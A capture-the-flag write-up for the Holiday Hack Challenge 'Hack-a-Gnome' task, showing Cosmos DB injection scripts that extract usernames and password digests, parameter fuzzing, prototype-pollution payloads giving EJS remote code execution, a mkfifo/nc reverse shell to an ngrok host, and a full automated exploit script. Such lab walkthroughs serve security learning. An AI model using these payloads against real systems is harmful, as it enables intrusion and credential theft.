<img src="../images/HackAGnomeBanner.png"
	alt="Hack-a-Gnome Banner"
	style="display: block; margin: 0 auto"/>
	
<img src="../images/HackAGnome.png"
	alt="Hack-a-Gnome"
	style="display: block; margin: 0 auto"/>


<img src="../images/HackAGnomeTerminal.png"
	alt="Terminal Login"
	style="display: block; margin: 0 auto"/>

The login terminal doesn't seem to give much informtion up; it only tells you the username or password is invaid. If it only gave information about one or the other, we might be able to tease out a valid user at least. There is no robots.txt file and I didn't see anything interesting in the source code.  


<img src="../images/HackAGnomeTerminalInvalid.png"
	alt="Invalid Credentials"
	style="display: block; margin: 0 auto"/>
		
The registration form, however, does tell us when a username is available. When we try to register, it says the registration is closed, but presumably a valid username will result in a different message.  

<img src="../images/HackAGnomeTerminalRegistration.png"
	alt="Registration"
	style="display: block; margin: 0 auto"/>
	
We can also induce a database error with a double quote:

<img src="../images/HackAGnomeTerminalDBError.png"
	alt="DB Error"
	style="display: block; margin: 0 auto"/>

This suggests that the backend database is Microsoft Azure Cosmos. With this information, we can try to craft an injection payload.

We get an error because our query is malformed.

<img src="../images/HackAGnomeTerminalDBErrorNoComment.png"
	alt="No comment"
	style="display: block; margin: 0 auto"/>

We need to properly comment out the remainde rof the query.  The payload 

```
"or 1=1-- 
```

should evaluate to false, telling the application that the username is not available, meaning it exists, and we should see a message saying the username is unavailable.

<img src="../images/HackAGnomeTerminalSuccessfulInjection.png"
	alt="Sucessful Injection"
	style="display: block; margin: 0 auto"/>

Similarly, for 
```
"or 2=1--
```
This will evaluate to true, meaning the result is not found, so we should get a message saying the username is available.  

<img src="../images/HackAGnomeTerminalInjectionAvailable.png"
	alt="Injected username available."
	style="display: block; margin: 0 auto"/>

The hint says to check what fields are defined with the [IS_DEFINED](https://learn.microsoft.com/en-us/cosmos-db/query/is-defined) function.  We can guess at a username field and see that the result comes back true:

<img src="../images/HackAGnomeTerminalUsernameField.png"
	alt="username field exists"
	style="display: block; margin: 0 auto"/>
	
With this information, we can craft an injection to tease out any usernames by using the STARTSWITH function of Azure Cosmos:

```
"or (STARTSWITH(c.username,"a"))--
```
returns true, telling the app the username is available, or the there is no username that starts with the letter "a". 

<img src="../images/HackAGnomeTerminalStartsWithA.png"
	alt="Username starts with a"
	style="display: block; margin: 0 auto"/>

whereas
```
"or (STARTSWITH(c.username,"b"))--
```
returns false, meaning there is a username that starts with "b".

We can automate this process with a script:

```python3
import string
import requests

def brute_usernames():
    names = []
    alphabet = string.printable.strip()
    print(f"Retrieving usernames...")
    for a in alphabet:
        parameter = ''
        username = a
        tried = []  
        while True:
            if (len(username) > 1) and ((username + alphabet[0]) in tried): # so we know to quit the while loop when we've tried the same name twice
                print(f"[+] {username}")
                names.append(username)
                break
            elif (len(username) == 1) and ((username + alphabet[0]) in tried):
                break
            for b in alphabet:
                parameter = username + b
                url = f"https://hhc25-smartgnomehack-prod.holidayhackchallenge.com:443/userAvailable?username=%22+OR+1=1+AND+STARTSWITH(c.username,\"{parameter}\")--"
                tried.append(parameter)
                response = requests.get(url)
                if "false" in response.text:
                    username += b
                    print(username)
                    break
    return names

names = brute_usernames()

for name in names:
    print(name)

```

<img src="../images/HackAGnomeTerminalBruteUsers.png"
	alt="Bruteforce Usernames"
	style="display: block; margin: 0 auto"/>
	
We should be able to do the same thing for the passwords, but there doesn't seem to be a password or hash field, as one might expect. We can fuzz the field with ffuf to look for common field names:

```
$ ffuf -w /usr/share/wordlists/SecLists/Discovery/Web-Content/burp-parameter-names.txt -u 'https://hhc25-smartgnomehack-prod.holidayhackchallenge.com/userAvailable?username=username=%22%20OR%20%28c.username%3D%22bruce%22%20AND%20IS_DEFINED%28c.FUZZ%29%29--' -fs 18 -fc 50
```  
-fs 18 filters out responses of size 18 (the false responses) and -fc filters out resposne code 500.

<img src="../images/HackAGnomeFUZZParameters.png"
	alt="Fuzzing Parameters"
	style="display: block; margin: 0 auto"/>

digest seems a likely candidate for our password field.  We can modify our script to tease out hashes:

```python3
import requests
import string

def brute_digest(names):
    digests = []
    alphabet = '0123456789abcdef'  # alphabet for an md5 digest
    for name in names:
        digest = ''
        print(f"Retrieving digest for {name}...")
        while len(digest) < 32:  # length of an md5 digest
            for a in alphabet:
                parameter = digest + a
                url = f"https://hhc25-smartgnomehack-prod.holidayhackchallenge.com:443/userAvailable?username=%22+OR+c.username=\"{name}\"+AND+STARTSWITH(c.digest,\"{parameter}\")--"
                response = requests.get(url)
                if "false" in response.text:
                    digest += a
                    break
        digests.append(digest)
        print(f"[+] {name}:{digest}")
    return digests

def brute_usernames():
    names = []
    alphabet = string.printable.strip()
    print(f"Retrieving usernames...")
    for a in alphabet:
        parameter = ''
        username = a
        tried = []
        while True:
            if (len(username) > 1) and ((username + alphabet[0]) in tried):
                print(f"[+] {username}")
                names.append(username)
                break
            elif (len(username) == 1) and ((username + alphabet[0]) in tried):
                break
            for b in alphabet:
                parameter = username + b
                url = f"https://hhc25-smartgnomehack-prod.holidayhackchallenge.com:443/userAvailable?username=%22+OR+1=1+AND+STARTSWITH(c.username,\"{parameter}\")--"
                tried.append(parameter)
                response = requests.get(url)
                if "false" in response.text:
                    username += b
                    break
    return names
    
names = brute_usernames()
digests = brute_digest(names)
```

<img src="../images/HackAGnomeDigests.png"
	alt="Retrieve Digests"
	style="display: block; margin: 0 auto"/>
	
I tried cracking these with the rockyou wordlist, but did not have any luck. They were available on [crackstation.net](https://crackstation.net):

<img src="../images/HackAGnomeCrackstation.png"
	alt="Crack Digests"
	style="display: block; margin: 0 auto;
	width: 85%; height: auto"/>
	
We're now able to login to the hackagnome site:

<img src="../images/HackAGnomeFactory.png"
	alt="Factory"
	style="display: block; margin: 0 auto;
	width: 85%; height: auto"/>

As the hints suggest, the movement commands don't work (we get an error about an incorrect canbus value).

<img src="../images/HackAGnomeFactoryCANBusError.png"
	alt="CAN Bus Error"
	style="display: block; margin: 0 auto;
	width: 85%; height: auto"/>
		
We have input control over the gnome_config_object values through the update name button.  (The AWSD buttons are intercepted as movement buttons, but we can intercept the request and use the whole alphabet.

<img src="../images/HackAGnomeInterceptUpdate.png"
	alt="Intercept Update"
	style="display: block; margin: 0 auto;
	width: 85%; height: auto"/>

Upon refreshing the statistics page, we see that the informatino has been updated.
  
<img src="../images/HackAGnomeUpdateName.png"
	alt="Update Name"
	style="display: block; margin: 0 auto"/>

We can also add a field to the data displayed:

<img src="../images/HackAGnomeAddKey.png"
	alt="Add Key"
	style="display: block; margin: 0 auto;
	width: 85%; height: auto"/>
	
<img src="../images/HackAGnomeCustomSubKey.png"
	alt="Subkey"
	style="display: block; margin: 0 auto"/>
	
Based on the hints, we are going to try [prototype pollution](https://cheatsheetseries.owasp.org/cheatsheets/Prototype_Pollution_Prevention_Cheat_Sheet.html).

We appear to have control over the \_\_proto\_\_ object: 

<img src="../images/HackAGnome__proto__.png"
	alt="__proto__ object"
	style="display: block; margin: 0 auto;
	width: 85%; height: auto"/>

Further testing for prototype polution I tried the following payloads:

```
{"action":"update","key":"settings","subkey":"__proto__.polluted","value":"true"}
```

<img src="../images/HackAGnomeLiteralString.png"
	alt="Attempt 1"
	style="display: block; margin: 0 auto;
	width: 85%; height: auto"/>

This appears to indicate the subkeys are treated as literal strings.

```
{"action":"update","key":"settings","subkey.__proto__":"polluted","value":"true"}
```

<img src="../images/HackAGnomeUndefined.png"
	alt="Attempt 2"
	style="display: block; margin: 0 auto;
	width: 85%; height: auto"/>

Trying to manipulate the \_\_proto\_\_ property of the subkey resulted in an undefined key.

Next I tried

```
{"action":"update","key":"__proto__","subkey":"polluted","value":"true"}
```

Although we didn't get any feedback onscreen, the HTTP response suggests successful pollution:

<img src="../images/HackAGnomePolluted.png"
	alt="Attempt 3"
	style="display: block; margin: 0 auto;
	width: 85%; height: auto"/>
	
Next I tried template injection:

```
{"action":"update","key":"__proto__","subkey":"outputFunctionName","value":"x;console.log(require('child_process').execSync('id').toString());//"}
```

This time, I got an error that revealed the back end was using an ejs library.

<img src="../images/HackAGnomeEJSError.png"
	alt="Attempt 4"
	style="display: block; margin: 0 auto;
	width: 85%; height: auto"/>
	
To draw the rest of the owl I tried:

```
{"action":"update","key":"__proto__","subkey":"outputFunctionName","value":"x;return global.process.mainModule.constructor._load('child_process').execSync('id').toString();//"}
```

<img src="../images/HackAGnomeRestOfTheOwl.png"
	alt="Rest of the Owl"
	style="display: block; margin: 0 auto;
	width: 85%; height: auto"/>
    
Upon refreshing the statistics page, we have RCE!

What this command is doing is essentially setting a variable named ouptutFunction name to x, then accessing Node.js's global.process object.  From that it gets the mainModule constructor and loads the child_process module.  Finally it executes our id command and converts the output to a readable string. The semicolon ends our statment and the // comments out any remaining ejs code.

Now that I had RCE, the goal was to get a call back to a public server.  I used [ngrok](https://ngrok.com/).  It does require an account, but there is a free tier.  It allows you to set up a semi-anonymous public server that points to your local machine.  

<img src="../images/HackAGnomeCallback.png"
	alt="Callback"
	style="display: block; margin: 0 auto;
	width: 85%; height: auto"/>

The ngrok error is simply because I didn't have my local server running.

I tried a bunch of shells but finally 

```
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f|sh -i 2>&1|nc <address> <port> >/tmp/f
```
worked.  I found the shell to be a little finicky, so I made a script to setup the shell and a web server.

<img src="../images/HackAGnomeShell.png"
	alt="Shell"
	style="display: block; margin: 0 auto;
	width: 85%; height: auto"/>

```
import requests
import sys
import json
from getpass import getpass
import http.server
import socketserver
import os
import threading
import urllib.parse

from creds import HHCid, ngrokToken, hackagnome_password, hackagnome_username

session = requests.session()
SERVER_PORT = 8082

class MyHandler(http.server.SimpleHTTPRequestHandler):
    def do_GET(self):
        if self.path == '/hello':
            self.send_response(200)
            self.send_header('Content-type', 'text/html')
            self.end_headers()
            self.wfile.write(b"<h1>Hello from the server!</h1>")
        else:
            super().do_GET() # Serve static files for other paths

def start_server():
    global SERVER_PORT
    with socketserver.TCPServer(("", SERVER_PORT), MyHandler) as httpd:
        httpd.serve_forever()
    print(f"[+] Comms channel set up at localhost:{SERVER_PORT}")


def login(url, identification,sid):
    # login
    burp0_url = f"{url}/login?id={identification}"
    print("[~] Hacking the mainframe...")
    burp0_cookies = {"_ga": "GA1.1.1321466736.1762799504", "_ga_F6ZZNPR5E5": "GS2.1.s1763218218$o29$g1$t1763218426$j60$l0$h0", "connect.sid": f"{sid}"}
    burp0_data = {"username": f"{username}", "password": f"{password}"}
    resp = session.post(burp0_url, cookies=burp0_cookies, data=burp0_data)
    if "Smart Gnome Control Panel Home" not in resp.text:
        print(f"[-] Locked out! {resp.status_code}. Mission failed.")
        exit(1)
    print("[+] I'm in!")


def pollute_prototype(url,sid):
    # pollute prototype
    print("[~] Deploying smoke screen...")
    message = '{"action":"update","key":"__proto__","subkey":"client","value":"true"}'
    message = urllib.parse.quote(message)
    burp0_url = f"{url}/ctrlsignals?message={message}"
    burp0_cookies = {"_ga": "GA1.1.1321466736.1762799504", "_ga_F6ZZNPR5E5": "GS2.1.s1763218218$o29$g1$t1763218426$j60$l0$h0", "connect.sid": f"{sid}"}
    resp = session.get(burp0_url, cookies=burp0_cookies)
    message = json.loads(resp.text)
    if message['data'] != "success":
        print("[-] Oh no! The wind blew away our cover! Mission failed.")
        exit(1)
    print("[+] *Hack* *hack* *cough*")

def confirm_exploit(url,sid):
    # check id
    print("[~] Checking ID...")
    message = '{"action":"update","key":"__proto__","subkey":"escapeFunction","value":"1; return global.process.mainModule.require(\'child_process\').execSync(\'id\').toString(); //"}'
    message = urllib.parse.quote(message)
    burp0_url = f"{url}/ctrlsignals?message={message}"
    burp0_cookies = {"_ga": "GA1.1.1321466736.1762799504", "_ga_F6ZZNPR5E5": "GS2.1.s1763218218$o29$g1$t1763218426$j60$l0$h0", "connect.sid": f"{sid}"}
    resp = session.get(burp0_url, cookies=burp0_cookies)
    message = json.loads(resp.text)
    if message['data'] != "success":
        print("[-] Invalid ID. Mission failed.")
        exit(1)
    
    # refresh to execute
    burp0_url = f"{url}/stats"
    burp0_cookies = {"_ga": "GA1.1.1321466736.1762799504", "_ga_F6ZZNPR5E5": "GS2.1.s1763218218$o29$g1$t1763218426$j60$l0$h0", "connect.sid": f"{sid}"}
    resp = session.get(burp0_url, cookies=burp0_cookies)
    if "id" not in resp.text:
        print("[-] Invalid id! To the gulag with you!")
    print(f"[+] ID {resp.text[:-1]} is valid.")


def setup_listeners():
    global SERVER_PORT
    # setup reverse shells and http server
    localPort = input("[?] Local Port: ")
    if localPort == "":
        localPort = 8081
    else: 
        try:
            localPort=int(localPort)
        except Exception as e:
            print("We can't find that port")
            exit(1)
    serverPort = input("[?] Comms frequency: ")
    if serverPort == "":
        serverPort = 8082
    else: 
        try: 
            serverPort = int(serverPort)
        except Exception as e:
            print("We can't find that frequeny")
            exit(1)
    SERVER_PORT = serverPort

    # requires free ngrok account authtoken
    with open ("/tmp/ngrok.yml","w") as f:
        text = f"""version: "3"
agent:
  authtoken: {ngrokToken}
tunnels:
  http-server:
    addr: {serverPort}
    proto: http
  revshell:
    addr: {localPort}
    proto: tcp
            """
        f.write(text)
    
    print(f"[~] Input code in terminal: $ ngrok start --config /tmp/ngrok.yml http-server revshell")
    attackUrl = input("[?] Confirm foreign address: ")
    if attackUrl == "":
        attackUrl = "8.tcp.ngrok.io"
    ngrokPort = input ("[?] Confirm foreign port: ") 
    if ngrokPort == "":
        ngrokPort = 14209
    print(f"[~] Rendevous coordinates:  $ nc -nlvp {localPort}")
    input("[?] Get to the chopper, now! Let us know when you're there...")
    return attackUrl,ngrokPort
    
def deploy_shell(url,sid,attackUrl,ngrokPort):

    command = 'rm /tmp/f; mkfifo /tmp/f; cat /tmp/f|sh -i 2>&1|nc'
    message = f'{{"action":"update","key":"__proto__","subkey":"escapeFunction","value":"1; return global.process.mainModule.require(\'child_process\').execSync(\'{command} {attackUrl} {ngrokPort} >/tmp/f\').toString(); //"}}'
    print(f"[~] Encoding message: {message}")
    message = urllib.parse.quote(message)
    burp0_url = f"{url}/ctrlsignals?message={message}"
    burp0_cookies = {"_ga": "GA1.1.1321466736.1762799504", "_ga_F6ZZNPR5E5": "GS2.1.s1763218218$o29$g1$t1763218426$j60$l0$h0", "connect.sid": f"{sid}"}
    resp = session.get(burp0_url, cookies=burp0_cookies)
    message = json.loads(resp.text)
    if message['data'] != "success":
        print("[-] Shot by a sniper! Mission failed.")
        print(f"[-] {message}")
        exit(1)
    
    try:
    # refresh to execute
        burp0_url = f"{url}/stats"
        burp0_cookies = {"_ga": "GA1.1.1321466736.1762799504", "_ga_F6ZZNPR5E5": "GS2.1.s1763218218$o29$g1$t1763218426$j60$l0$h0", "connect.sid": f"{sid}"}
        print(f"[~] It's all up to you now, agent {username}. Press Ctrl^C to end mission.")
        resp = session.get(burp0_url, cookies=burp0_cookies)
        message = json.loads(resp.text)
        if message['data'] != "success":
            print("[-] Chopper was shot down! Mission failed.")
            exit(1)
    except KeyboardInterrupt:
        pass
    except Exception as e:
        pass
    finally:
        os.system("rm /tmp/ngrok.yml")
        print("[+] Godspeed.")

if __name__ == "__main__":
    
    ##### get input #####
    print("[~] Gathering data... Press enter for default")
    username = input("[?] Who goes there? ")
    if username == "":
        username = f"{hackagnome_username}"

    password = getpass("[?] What's the password? ")
    if password == "":
        password = f"{hackagnome_password}"

    url = input("[?] Where is your destination, agent? ")
    if url == "":
        url = "https://hhc25-smartgnomehack-prod.holidayhackchallenge.com:443"

    identification = getpass("[?] Agent id? ")
    if identification == "":
        identification = f"{HHCid}"

    sid = input("[?] SID papers, please: ") # enter sid if you have it, otherwise we'll grab one
    if sid == "":
        print(f"[~] No papers?  No problem.  Forging papers...")
        resp = requests.get(f"{url}/login")
        cookies = resp.cookies
        sid = cookies['connect.sid']
        print(f"[+] Here are your documents.")

    login(url,identification,sid)
    pollute_prototype(url,sid)
    confirm_exploit(url,sid)
    attackUrl,ngrokPort = setup_listeners()

    # Start local http server
    server_thread = threading.Thread(target=start_server)
    server_thread.daemon = True  # Allow the main program to exit even if the server is running
    server_thread.start()
    
    # execute reverse shell
    deploy_shell(url, sid, attackUrl, ngrokPort)
```

This script assumes you have a file called creds.py in the same directory as your script.  In there is you Holiday Hack id and ngrok token. It creates a ngrok configuration file in the /tmp folder.  Follow along with the instructions on screen to setup your ngrok listener and http server.  Then all you need is the connect.sid cookie from your actual session to ensure you're connected to the same instance. This can be retreived with Burp Suite or through your browser's developer tools.

<img src="../images/HackAGnomeSid.png"
	alt="Sid"
	style="display: block; margin: 0 auto;
	width: 85%; height: auto"/>

Once in, I tried upgrading my shell.  The following sequence of commands is supposed to provide a full shell with tab complete, Ctrl^C and the ability to use text editors.  I find them to be hit or miss.  Your mileage may vary.

```
$ python3 -c 'import pty; pty.spawn("/bin/bash")'
root@6cf454a69b60:/app# 
Ctrl ^Z to background the shell
(back on local machine)
(make sure your window is the size you want it first)
$ stty raw -echo
$ stty size
$ reset
(note the <rows> and <columns> of your shell, and don't resize your window)
$ fg
(back on the remote machine)
root@6cf454a69b60:/app# export SHELL=bash
root@6cf454a69b60:/app# export TERM=xterm-256color
root@6cf454a69b60:/app# stty rows <rows> columns <columns>
root@6cf454a69b60:/app# reset
```

After reviewing the README.md the I copied the canbus_client.py file to my local machine to examine it. I altered it to take commands in a loop, and increment the integer value of the command by one each time until I saw movement on the screen.

```
    if args.command == "listen":
        listen_for_messages(bus)
    else:
        command_id = 0						# start the command at 0
        while True:
            try:
                command = input()           # take a commmand value
                if command == "":
                    command_id +=1			# if enter, increment command value
                else:
                    command_id = int(command)
                print(f"Sending {command_id} hex{command_id}")
                #command_id = COMMAND_MAP.get(args.command)
                #print(command_id, 0x656)
                #if command_id is None: # Should not happen due to choices constraint
                #    print(f"Invalid command for sending: {args.command}")
                #    bus.shutdown()
                #    sys.exit(1)
                send_command(bus, command_id)
                # Give a moment for the message to be potentially processed if listening elsewhere
                time.sleep(0.1)
            except KeyboardInterrupt:
                break
            except Exception as e:
                print(e)
                continue

    # Shutdown the bus connection cleanly
    bus.shutdown()
    print("CAN bus connection closed.")

if __name__ == "__main__":
    main()
```

Now, I just press enter until the robot moves and find what values are actually associated with which movement.

<img src="../images/HackAGnomeCANBusClient2.png"
	alt="CAN Bus client augmented"
	style="display: block; margin: 0 auto;
	width: 85%; height: auto"/>
	
<img src="../images/HackAGnomeCANBusCorrectValues.png"
	alt="CAN Bus client augmented"
	style="display: block; margin: 0 auto;
	width: 85%; height: auto"/>
	
0x201, 0x202, 0x203 and 0x204 correspond to the decimal values 513, 514, 515 and 516, or up, down, left and right, in that order.

From here, I could just enter the decimal values to navigate the robot.

<img src="../images/HackAGnomeCANBusClear.png"
	alt="Factory floor cleared"
	style="display: block; margin: 0 auto;
	width: 85%; height: auto"/>
	
<img src="../images/HackAGnomePwned.png"
	alt="Hack-a-gnome Pwned"
	style="display: block; margin: 0 auto;
	width: 85%; height: auto"/>
	
<h4 style="text-align: left;"><a href="GnomeTea.md" style="text-decoration: none; color: red"</a><< Gnome Tea</h4><h4 style="text-align: right;"><a href="SnowCatRCEandPrivEsc.md" style="text-decoration: none; color: green"</a>Snowcat RCE & Priv Esc >></h4>